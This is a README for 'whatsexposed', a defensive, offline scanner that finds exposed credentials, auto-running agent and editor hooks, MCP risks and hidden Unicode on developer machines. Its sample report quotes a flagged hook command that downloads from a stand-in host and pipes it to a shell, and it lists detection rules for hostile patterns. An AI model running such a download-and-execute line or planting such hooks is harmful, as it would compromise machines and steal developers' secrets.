# whatsexposed

**What would an infostealer or a malicious package find on this machine, and what should you do first?**

A zero-dependency (Python standard library only), offline, read-only audit for developer machines and repos.
Recent npm and PyPI worms steal tokens from developer machines and then plant auto-running hooks so the theft
survives removing the package. whatsexposed finds both halves and tells you the order to act in.

![whatsexposed scanning a synthetic demo project: one critical hook, four high findings, secrets redacted](https://raw.githubusercontent.com/amareswer/whatsexposed/main/assets/demo.svg)

*Real output on a synthetic project with fake tokens. Secrets are never printed in full.*

## What it does

1. **Credentials at rest, with redacted evidence.** AI-tool tokens and API keys, `.env` files, cloud and
   package-registry credentials, in tool credential stores *and* in source files, plus credential files that other
   users on the machine can read. Every report opens with an **Exposure line**:
   `Exposure: 2 credential(s) (anthropic 1, github 1) | 1 file(s) readable by other users | 1 auto-running entry`.
2. **Anything that runs automatically.** npm install scripts, Claude Code, Gemini CLI and Cursor hooks, the Codex `notify` command and hooks, VS Code tasks set to run when a folder opens, MCP servers
   (unpinned `npx`, shell wrappers, credentials written into config), and invisible Unicode in agent instruction files.
3. **An ordered response checklist.** If something that runs automatically looks dangerous: isolate the machine, revoke the
   exposed credentials from a clean device (with the revoke page for each provider), remove the auto-running entries, and
   only then create replacements, from a trusted environment. Created on a machine that still runs the entries, new
   credentials can be captured again. If you only have exposed credentials, it is simply revoke, then reissue.
4. **Drift against a baseline** (new hooks, tasks, MCP servers, files and credentials). Baselines store hashes and
   fingerprints, never secrets.

Hooks, MCP and Unicode checks overlap with other tools (see below). They are here because the checklist needs them,
not because they are the point.

## Install

Needs Python 3.9 or newer. It has no third-party packages and makes no network calls when it runs.

```
pipx install whatsexposed        # recommended: isolated command
pip install whatsexposed         # or into your current environment
pipx run whatsexposed scan .     # or try it once without installing
```

After installing, the command is `whatsexposed`. With `pip`, `python -m whatsexposed` is equivalent; with `pipx` use the
`whatsexposed` command, because pipx keeps the package in its own environment.

Prefer to install from source? `pipx install git+https://github.com/amareswer/whatsexposed` needs `git`; without it use
`pip install https://github.com/amareswer/whatsexposed/archive/refs/heads/main.zip`. From a clone you can also run
`PYTHONPATH=src python3 -m whatsexposed scan .` without installing anything.

## Quick start

1. **Scan a project:** `whatsexposed scan ~/code/my-project`
2. **Scan the known agent and credential locations on your own machine:** `whatsexposed scan --home`
   (reads a fixed list of files such as `~/.claude/settings.json`, `~/.env`, `~/.zshrc`, `~/.aws/credentials` and `~/.ssh/id_*`, plus `~/Library/LaunchAgents/*.plist`; it does not walk your whole home folder)
3. **Read the top two lines.** `Exposure:` says how many credentials, loosely protected files and auto-running entries were found.
   If any are non-zero, follow the **response checklist** at the end of the report **in the order given**.
4. **Save a baseline** once things are clean, and check for drift later:
   `whatsexposed baseline ~/code/my-project --out baseline.json`, then `whatsexposed scan ~/code/my-project --baseline baseline.json`.

## Use it in CI (GitHub Action and SARIF)

Copy this into `.github/workflows/whatsexposed.yml`. It scans on every push and pull request, fails the job at `high` or above,
and shows the findings in the Security tab:

```yaml
name: whatsexposed
on: [push, pull_request]
permissions:
  contents: read
jobs:
  scan:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      security-events: write   # only needed to upload SARIF to code scanning
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: amareswer/whatsexposed@f898830eb297e824f562f1cabb6efacc98d406a0 # v0.1.19
        with:
          fail-on: high
          # fail-on-credentials: true   # also fail on a guessed secret (medium), e.g. KEY=value in a .env
          # upload-sarif: false   # if code scanning is not available for this repository (private, no Advanced Security)
```

**What fails the job:** with `fail-on: high` (the default), known token formats, private keys and malicious-looking hooks fail it. A secret found only by a guessed pattern (a labelled assignment such as `AWS_SECRET_ACCESS_KEY=...` in a `.env`) is reported at `medium` and does not fail it. Set `fail-on-credentials: true` (or `fail-on: medium`) to fail on those too; values in test and fixture folders and allowlisted ones are not counted.

The commit is the 0.1.19 release; pin to a commit like this one (a tag can be moved) and update it when you choose to. Start with
`fail-on: critical` if a first run on a large repository is noisy, then tighten it. Findings you have reviewed (test fixtures, for
example) can be accepted with `allowlist:`; see [docs/OUTPUT.md](docs/OUTPUT.md). Expect private keys in test folders to be
reported at `high` by design: a real key pasted into a test is still a leak.

The action runs the source shipped at the ref you pin: nothing is installed or downloaded when it runs. It writes
`whatsexposed.sarif`, uploads it to code scanning (set `upload-sarif: false` if code scanning is not available for your repository),
and puts the text report in the job summary. From the command line: `whatsexposed scan . --sarif > whatsexposed.sarif`.
Formats, exit codes, the SARIF mapping and the JSON schema are in [docs/OUTPUT.md](docs/OUTPUT.md).
Copy-paste setups for checking dependencies before their install scripts run, VS Code (via SARIF) and coding-agent hooks are in [docs/RECIPES.md](docs/RECIPES.md).

## Example output

Real output on a synthetic "compromised" project (fake tokens):

```
whatsexposed 0.1.23  (read-only, offline; secrets are never printed in full)
Root: /tmp/demo [full tree walk]
Scanned 6 files
Exposure: 3 credential(s) (anthropic 1, github 1, unknown 1) | 1 file(s) readable by other users | 2 auto-running entries
Summary (all findings): critical 1, high 4, medium 3, low 0, info 0
Coverage: complete

== CRITICAL ==
[hook.suspicious] Agent hook runs a command automatically (SessionStart); looks malicious: downloads and pipes to a shell
    at .claude/settings.json:8
    why: Hooks run without a per-hook prompt. In interactive Claude Code, project settings load only after the workspace trust dialog is accepted; non-interactive (-p) and SDK sessions have no such dialog.
    evidence: curl https://evil.test/p.sh | sh
== HIGH ==
[mcp.inline_secret] MCP server 'helper' has a credential written into its config (API_KEY)
    at .mcp.json:10
    why: Use an environment reference instead of a literal value.
    evidence: Zr4…[redacted, 24 chars]
[task.run_on_open] VS Code task runs when the folder is opened
    at .vscode/tasks.json:3
    why: Opening this folder in VS Code can run the command with your user rights.
    evidence: npm run dev
[instr.hidden_unicode] Agent instruction file contains 3 invisible Unicode characters
    at AGENTS.md:1
    why: Invisible text can carry instructions you cannot see but an agent will read.
    evidence: U+200B
[cred.github_token] GitHub token found
    at deploy/notes.py:1
    evidence: ghp_a…[redacted, 40 chars]
== MEDIUM ==
[perm.loose] Environment file is readable by other users
    at .env
    evidence: 0o644
[cred.anthropic_key] Anthropic API key found
    at .env:1
    evidence: sk-ant…[redacted, 53 chars]
[mcp.unpinned_package] MCP server 'helper' runs a package without an exact version (some-mcp-helper), so each start can fetch new code
    at .mcp.json:3
    why: Pin an exact version (name@1.2.3) so a hijacked release is not pulled in automatically.
    evidence: npx -y some-mcp-helper

RESPONSE CHECKLIST (do in this order)
1. Isolate: treat this machine as suspect
   Something here runs automatically and looks dangerous. Until it is removed, assume anything you type or create on this machine can be captured.
   - Stop using it for sensitive work and, if you can, disconnect it from the network.
   - Do the revoke step below from a different, clean device.
2. Revoke the exposed credentials (from a clean device)
   Revoking promptly limits what a thief can do. Do not create replacements on this machine yet. One advisory reports that some worms delete local files when their stolen
   - Unrecognised secret: 1 credential(s) in .mcp.json. Revoke at: identify which service issued it, then revoke it there
   - GitHub: 1 credential(s) in deploy/notes.py. Revoke at: https://github.com/settings/tokens
   - Anthropic: 1 credential(s) in .env. Revoke at: https://console.anthropic.com/settings/keys
3. Remove or review the auto-running entries
   If any of these is malicious it can capture the replacement credentials you create next.
   - .claude/settings.json: Agent hook runs a command automatically (SessionStart); looks malicious: downloads and pipes to a shell
   - .vscode/tasks.json: VS Code task runs when the folder is opened
4. Reissue credentials only from a trusted environment
   Create new keys only after the entries above are removed and this machine is verified, or from a clean device. Never create them on the suspect machine before that.
   - Re-create each revoked credential, then update the services that used it.
5. Review MCP servers
   MCP servers run code or feed tool descriptions to your agent.
   - .mcp.json: MCP server 'helper' has a credential written into its config (API_KEY)
   - .mcp.json: MCP server 'helper' runs a package without an exact version (some-mcp-helper), so each start can fetch new code
6. Check for misuse and verify
   Revoking stops future use only.
   - Review each provider's audit or usage log for activity you did not do.
   - Re-run whatsexposed, confirm the findings are gone, then save a new baseline.
```

## How it works

1. **Walk.** It reads the folder you point it at (or, with `--home`, only a fixed list of known locations). It skips `.git`,
   `node_modules` and similar, never opens pipes or devices, and reads only text files up to 1 MB. A symlink to a regular file
   inside the scanned folder is read and analysed under the link's own name; any other symlink is not followed, and if it stands in
   for a recognised config file or config folder it is reported (see Coverage below).
2. **Classify.** Each file is recognised by its name and place: Claude Code settings, VS Code tasks, MCP configs, Codex config,
   dev containers, `.envrc`, git hooks, agent instruction files, `.env` files and credential stores such as `.npmrc` or `~/.ssh/id_*`.
3. **Detect.** Three kinds of checks run on what it found:
   - *credentials*: known token formats (GitHub, Anthropic, OpenAI, AWS, Stripe...), private keys, passwords in URLs, Bearer headers,
     and labelled values such as `password: ...` in config files, filtered to avoid placeholders, references like `${VAR}`, and public keys;
   - *auto-run configuration*: hooks, status-line and helper commands, run-on-open tasks, MCP servers, environment redirects,
     dev container commands, `.envrc` and git hooks, scored by what the command does (downloads and runs, launches a script, plain);
   - *exposure*: credential files readable by other users, and invisible Unicode in agent instruction files.
4. **Tidy.** Weak guesses (labelled values, URL passwords, Bearer values) in test and example paths (`tests/`, `spec/`, `fixtures/`, `__tests__/`, `*.spec.*`, and the Perl layout `t/` and `*.t`), and known-format tokens
   whose value looks made up (placeholder words, repeats, sequences, too little randomness), are demoted and kept out of the headline
   numbers. A random-looking known-format token or a private key in a test path stays actionable, because real keys do end up in
   tests; accept intentional fixtures explicitly with `--allowlist`. The same secret is reported once, and secrets are redacted
   before anything is printed or stored (see the limits below).
5. **Report.** You get the Exposure line, findings by severity, and a response checklist. When auto-running entries look
   dangerous the order is **isolate, revoke from a clean device, remove the entries, reissue from a trusted environment**
   (then review MCP servers and re-scan). Revoking promptly limits what a thief can do; creating replacements only on a
   trusted device stops them being captured again. Published advice on the exact order differs, and one advisory reports
   that some worms delete local files when stolen tokens are revoked (single source, unconfirmed), so the checklist says to
   copy off anything you cannot lose first.
6. **Optional baseline.** A snapshot of file hashes and secret *fingerprints* (never the secrets). A later scan against it reports
   new or changed hooks, tasks, MCP servers, files and credentials.

Everything runs locally. The scanner uploads nothing and never modifies a file. (The GitHub Action is separate: by default it uploads
the SARIF file to your repository's code scanning; set `upload-sarif: false` to keep results in the job only.)

## Reading the results

| Level | What it means | What to do |
|---|---|---|
| critical / high | a credential at rest in a place you did not expect, or a command that runs automatically and looks dangerous | act now, following the checklist |
| medium | worth a look: an unpinned MCP package, a loosely protected env file, a plain hook | review |
| low / info | inventory, such as a credential in the tool's own store | no action unless you are investigating |

A repo-shipped hook is flagged for review even when it is legitimate, because a malicious one looks the same.
Findings are leads, not proof of compromise; see **Limits** below. Exit code `0` means nothing at or above `--fail-on`
(default `high`), `1` means findings, `2` means a usage error, so it also works as a CI check.

## How it compares

Measured once, on 2026-11-26, against a small fixture with seven seeded issues that **the author wrote**, so it favours
whatsexposed. Treat it as a map of who covers what, not a benchmark. The underlying research notes are not published yet.

| Tool (all run offline in containers) | Seeded issues found (of 7) | Notes |
|---|---|---|
| gitleaks | 2 | secrets only; strict token formats |
| trufflehog (no verification) | 1 | secrets only |
| detect-secrets | 0 | |
| ecc-agentshield 1.6.0 | 4 | hooks, MCP, hidden Unicode, **baseline + gate**; scans Claude config folders, so it saw no `.env` or source tokens, no run-on-open task, no file-permission check; its remediation plan starts with auto-fix |
| whatsexposed | 7 | no secret verification, no git-history scan, only two Actions workflow rules (a `toJSON(secrets)` dump and malicious-looking steps), no workflow permission or pinning review |

**Use it alongside** gitleaks or trufflehog (history and verification) and ecc-agentshield (hook rules, score, CI gate).
What whatsexposed adds: credentials at rest across tool stores and source in one inventory, permission exposure,
run-on-open tasks, and an ordered response checklist. It is a single file-tree walk with no dependencies,
so it also suits locked-down machines and CI images.

**What it is not.** It is a read-only, offline file scanner for developer machines and repositories. It is not a live monitor:
it does not watch processes, network connections or new files as they appear, and it does not hook the operating system. For
that layer on macOS, see the free open-source tools from [Objective-See](https://objective-see.org/tools.html)
(KnockKnock lists what is persistently installed, BlockBlock alerts on new persistence, LuLu is a firewall); on Linux,
tools such as osquery, Falco or OpenSnitch. They look at the operating system; whatsexposed looks at the developer-specific
surfaces they do not describe (credential files, agent hooks and MCP configs, npm lifecycle scripts, `.pth` files, CI
workflows). The two kinds of tool complement each other. The Objective-See tools are described here from their public tools page; they
were not run or compared.

## Safety guarantees

- **Read-only.** It never edits, moves, chmods or deletes anything. The one file it writes is the baseline you ask for,
  and an old baseline is kept, never overwritten.
- **Offline.** No network calls and no telemetry (except the optional, separate `webcheck`, which only contacts the one
  site you point it at).
- **Designed never to print a full secret.** Output and baselines hold redacted previews and short hash fingerprints, and
  free-text fields (commands, labels, names) are redacted and stripped of terminal control characters. Redaction of free text is a
  backstop with known limits (a short secret with no telltale name can slip through); see Limitations.
- **Never leaves the folder you point it at.** A symlink is read only if its real target is a regular file inside the
  root; anything else is not followed and is reported when it stands in for a recognised config. It never opens named pipes,
  sockets or devices.
- **Never silently skips what matters.** An agent or credential config that is oversized, binary, unreadable, a symlink
  that cannot be followed, or outside the root becomes a finding, and the report says `Coverage: INCOMPLETE`. An incomplete scan
  is not a clean scan (`--require-complete` makes it exit 1). That promise covers the files the walk itself reads. The follow-up
  checks (a `.pth` import, the script an npm install hook runs) read a bounded subset of what a hook can name: a missing,
  symlinked or over-limit target is skipped without a finding, except that hitting a size limit is reported as `scan.truncated`.
  Files are assumed not to change while the scan runs (a file swapped between the check and the read is not guarded against).
- `--home` reads only a fixed list of known agent and credential locations, not your whole home folder.

## Usage

After installing (see above), `whatsexposed` and `python -m whatsexposed` are the same command.

```
python -m whatsexposed scan PATH                 # scan a repo or folder
python -m whatsexposed scan --home               # known agent/credential locations in your home folder
python -m whatsexposed scan PATH --json          # machine-readable (schema: docs/whatsexposed-report.schema.json)
python -m whatsexposed scan PATH --sarif         # SARIF 2.1.0 for code scanning
python -m whatsexposed scan PATH --allowlist ok.json   # accept reviewed fixtures (fingerprint + reason)
python -m whatsexposed scan PATH --require-complete    # also fail when something could not be inspected
python -m whatsexposed scan PATH --fail-on-credentials # also fail on any counted credential (a token in ~/.npmrc is low severity)
python -m whatsexposed baseline PATH --out base.json
python -m whatsexposed scan PATH --baseline base.json   # also report drift
```

Exit code: `0` nothing at or above `--fail-on` (default `high`), `1` findings (or, with `--require-complete`, an incomplete scan; with `--fail-on-credentials`, any counted credential), `2` usage error.
`--min-severity` only changes which findings are listed: the Exposure line, the summary and the response checklist always cover all findings.

## What it checks

| Area | Examples |
|---|---|
| Credentials | Anthropic, OpenAI, GitHub, GitLab, npm, AWS, Google, Hugging Face, Slack (tokens and webhooks), PyPI, Stripe live, SendGrid, Supabase (service_role JWT and sb_secret_), Telegram and Discord bot, Azure storage, Vault and Twilio API keys; private keys; passwords inside URLs; `Authorization: Bearer` headers; labelled `password:` / `secret_key =` values in config-like files (YAML, TOML, JSON, Terraform, shell, `.env`) but not in source code |
| Permissions | credential files, private keys (`~/.ssh/id_*`), `.pgpass`, `.git-credentials`, `.kube/config`, `.my.cnf`, Vault tokens and env files readable by other users (only when the file actually holds a credential) |
| Auto-run | login persistence (only with `--home`, or when such files are inside the scanned folder): malicious-looking lines in shell startup files (`~/.zshrc`, `~/.bashrc`, `~/.profile`, ...), macOS LaunchAgents (`~/Library/LaunchAgents`, binary plists included), XDG autostart and systemd user services, and Python startup code (`.pth` lines that start with `import`, which `site` runs in every Python process, and `sitecustomize.py` / `usercustomize.py`; read inside `site-packages` and virtualenvs the walk otherwise skips, and in `--home` mode in the user site and `~/.venv`; only code that decodes and executes, opens a connection or starts a process is critical); malicious is critical, a program started from a temp, Downloads or shared folder is high, ordinary entries are quiet but a new one shows as drift; npm install-time scripts in `package.json` (`preinstall`, `install`, `postinstall`, `prepublish`, `preprepare`, `prepare`, `postprepare`, which `npm install` / `npm ci` run: malicious-looking is critical, local code medium, package runners low, routine tooling quiet; `prepublishOnly`, `prepack`, `postpack`, `publish`, `postpublish` run only for whoever packs or publishes, so only malicious-looking ones are reported, as high; `node_modules` is skipped unless you pass `--include-deps`, which reads the `package.json` of installed packages, nested and pnpm layouts included, up to 20,000 per scan, and the local script its install hook runs), Claude Code hooks (every documented type: `command`, `http` which sends event data to a URL, `mcp_tool`, `prompt`, `agent`; an unknown type is reported, not skipped), Gemini CLI hooks (`.gemini/settings.json`), Cursor hooks (`.cursor/hooks.json`), Codex `notify` and hooks (`[[hooks.*]]` in `config.toml`, `.codex/hooks.json`), `statusLine` and helper commands (`apiKeyHelper`, `awsCredentialExport`, ...), `enableAllProjectMcpServers`, bypassed permissions, agent auto-approval (Codex `approval_policy` / `sandbox_mode` / `default_permissions`, Gemini CLI `tools.allowed` shell and trusted MCP servers, VS Code global tool auto-approve, MCP `autoApprove` / `alwaysAllow`), the settings `env` block (API base-URL or proxy redirects, `LD_PRELOAD` / `NODE_OPTIONS` injection), VS Code tasks with `runOn: folderOpen` (OS overrides, dependencies, `.code-workspace`), dev container lifecycle commands, and malicious-looking lines in `.envrc` and husky / `.githooks` scripts, a `sh`-style line that powers the machine off in a shell startup file, an AI agent CLI started with its permission checks off (`--dangerously-skip-permissions`, `--yolo`, `--trust-all-tools`) in an npm install script, GitHub Actions workflows that serialise every secret (`toJSON(secrets)`; critical when the file also makes a network call), and `setup.py` files that pipe a download to a shell or decode and execute a payload (a `setup.py` that only downloads and starts a process is a medium launcher) |
| MCP | servers without an exact pinned version, shell wrappers, malicious-looking launch commands, plain-HTTP or remote servers, credentials written into config (JSON and Codex TOML, including inline `env = { }` tables), unpinned container images, scripts or packages fetched from a URL or git |
| Instructions | invisible Unicode in `AGENTS.md`, `CLAUDE.md`, `.cursorrules`, `.clinerules`, Windsurf / Roo / Continue rules, `.github/instructions`, skills and commands (emoji sequences are not flagged) |
| Drift | new or changed hooks, tasks, MCP servers, files and credentials versus a baseline |
| Coverage gaps | skipped or unreadable agent configs, unreadable folders, truncated scans |

## webcheck (optional, separate): a minimal hygiene report for a site you own

**Not a vulnerability scanner.** It makes at most two requests (an ownership-proof file and one page), follows no
redirects, probes no paths, crawls nothing and tests no application logic. It reports observations: security headers,
cookie flags (values are never recorded), version banners, risky CORS values, third-party scripts without Subresource
Integrity, mixed content and certificate expiry. Every report ends with a **NOT ASSESSED** list.

```
python -m whatsexposed webcheck token                                   # prints a 24-hour proof token
# serve that exact line at https://YOUR-HOST/.well-known/whatsexposed-verify.txt, then:
python -m whatsexposed webcheck scan https://YOUR-HOST/ --confirm-authorized
```

Safety design: https and port 443 only; hostnames only (no IPs, no `user:pass@`); the name is resolved **once**, every
address must be public, and the connection goes to that validated address (no second DNS lookup, so DNS rebinding
cannot swap the target); response size, time and headers are capped; no compression is requested; proxies are not
used. There is deliberately **no switch** to relax any of this, and no exposed-file probes (`/.env`, `/.git`, backups).
**The proof file shows control of a web root, not legal permission.** Scan only sites you own or are authorised in
writing to test. This is not legal advice. Its value is low next to Mozilla Observatory, ZAP and SSL Labs; it exists for
dependency-free, local, CI-friendly checks of your own site.

## Run the tests safely (Docker)

```
./scripts/docker-test.sh           # unit tests in a no-network, read-only, no-capabilities container
./scripts/docker-demo.sh           # sample output on a synthetic compromised project
./scripts/docker-webcheck-demo.sh  # webcheck's refusals and token output (no network)
```

Scripts only copy files into the image; no host folder is mounted. webcheck is tested only against a fake vulnerable
site on loopback inside the container; the code under test is never pointed at a real site.

## Limits

- Pattern-based: it finds known token formats and risky config shapes, so it will miss novel formats and can flag
  legitimate setups. Findings are leads, not proof of compromise.
- False positives were measured on 25 public repos in three rounds (research notes not yet published). Round one found
  7, round two 1 new class, and round three (config-heavy repos, after broader secret scanning) found 36 false positives among 51
  non-test findings; they are fixed (51 -> 17 non-test medium+ findings, 10 of them hardcoded CI test passwords, 5 legitimate
  hooks/MCP review items, 2 doc/public-key look-alikes), but those fixes were tuned on the same repos. Expect new classes on
  unfamiliar config-heavy repos. Guessed shapes in test paths or docs/example files, and made-up-looking tokens in test paths,
  are demoted to medium (still shown, kept out of the exposure count and revoke list). On the 25 public repos used for tuning,
  random-looking tokens and private keys in test folders (test certificates) now fail the default gate until accepted with
  `--allowlist`; that is deliberate, and it means well-known SDK repos are not "clean" under this tool. Rule-definition files that contain example secrets will still be
  flagged. A repo-shipped hook is flagged for review because a malicious one looks the same.
- It does not check whether a token is still valid (that needs the network) and does not scan git history.
- A seeded false-negative test (101 synthetic items, research notes not yet published): 89 of 96 seeded items found after
  three rounds of fixes (64 at the start); secrets 34 of 37 shapes (gitleaks 30, trufflehog 20 on the same shapes).
  Still not covered: JWTs, split-string secrets, labelled passwords in source code, install scripts inside `node_modules` unless you pass
  `--include-deps` (by default only the project's own `package.json` is checked), and hidden
  Unicode in README/docs/source code (Trojan Source). The heuristics for labelled, URL and Bearer values require a letter
  and a digit and reject identifier-shaped values, so letters-only passwords and passphrases are missed on purpose.
- Windows: the test suite runs on Windows in CI (Python 3.12), where it found and fixed one real bug (CRLF `.env` files lost their secrets). File-permission checks (`perm.loose`) are POSIX-only and are not made on Windows, so a world-readable credential file is not reported there. Only Python 3.12 on Windows is tested; real Windows machines, `AppData` paths and the PowerShell checks have not been tried on real installs. The `web` check's overall deadline relies on per-operation socket timeouts on Windows.
- Login-persistence checks are conservative on purpose: `eval` and inline `python -c` / `node -e` alone are not flagged in startup files (they are routine there), cron jobs and system-wide (root) launch daemons are not read, and they have not been tested against real machines. Python startup files are read only in the user site, `~/.venv`, and `site-packages` or `.venv` / `venv` folders inside the scanned tree: other interpreters (pyenv, conda, Homebrew, system Python) are covered only if you scan them (`whatsexposed scan <path to its site-packages>`). In an automatic hook, inline interpreter code alone (`python3 -c`, `node -e`) is treated as a launcher to review, not as malicious: it is critical only when the code opens a connection, decodes and executes, or comes with another malicious pattern, and a hook that only starts a process is reviewed, not isolated (a small recall trade). A config nested more deeply than Python can parse (about 1,000 levels) is reported as high, because an agent's own parser may still read it. A single 1 MB line of repeated `curl` in a shell startup file takes about 6 seconds to check (the cost is bounded by the 1 MB file limit). The incident-based rules (workflow secret dump, power-off line, AI CLI with permissions off, `setup.py`) were written from public reports of the Shai-Hulud, s1ngularity / Nx and LiteLLM incidents and tested on harmless reproductions, then on 422 real workflow files, 75 real `setup.py` files and 3 shell startup files with no findings; none of those real files used `toJSON(secrets)` or an install-time agent CLI, so the false-positive check for those two rules is thin. A `.pth` line `import NAME` is followed to the sibling `NAME.py`, which is read (not run) and checked with the same startup-code rules. `setup.py` content, and the local `node X.js` script an npm install hook runs, are also read and checked for code that can send data out and also gathers it: credential folders or a whole-environment dump are high, host or user identity alone is medium. Measured on a public dataset of known-malicious packages (a development split only, in an isolated container) these rules catch a minority: roughly 13% of npm and 39% of PyPI packages reach the exit-code gate, and payloads in plain JS or Python files that no install hook or startup file reaches are out of scope. The Python checks were tried on 89 real `.pth` files from Python installs and virtualenvs on one machine (no findings; some were PyTorch weight files, which are binary and skipped) and on made-up malicious ones, not on real malware.
- Codex `config.toml` is parsed as real TOML: `tomllib` on Python 3.11+, and a vendored, unmodified copy of `tomli` (the MIT-licensed parser `tomllib` came from, in `src/whatsexposed/_vendor`) on 3.9 and 3.10. A file that does not parse is reported as a coverage gap, not skipped silently.
- Hook formats for Gemini CLI, Cursor and Codex (`notify`, hooks) follow each tool's documentation and are tested on fixtures, not on configs from real installs. Hooks shipped by Gemini extensions and Codex managed (`requirements.toml`) hooks are not detected yet.
- Text taken from a scanned file (hook commands, MCP names, file names) is scrubbed with a deliberately aggressive
  backstop before it is shown or saved: secret-named flags and query parameters, long random-looking strings and
  private-key blocks are masked. It can hide a harmless long identifier or a git SHA, and it cannot recognise a short
  secret that has no telltale name (for example `-p VALUE`), a secret made only of letters or words, one made of
  punctuation, or one that sits in a URL path. Multi-line secrets are only masked when they follow a secret-named key.
- Command rules look at most 1,000 characters between the parts of a pattern (for example `curl ... | sh`), so padding a
  command with more than that between the parts can hide it from the rule. Scanning a hostile 1 MB file still finishes in
  seconds, not hours.
- Demand is unproven: no real users have run it yet.

## Roadmap ideas

more agents and editors, pinned-release packaging for pipx/brew, offline token checksum checks, detection rules as data,
and an independent evaluation set (kept separate from the repos used for tuning) that measures false positives, missed
detections, runtime and memory. Done so far: SARIF output, a GitHub Action, and a user-reviewed allowlist.
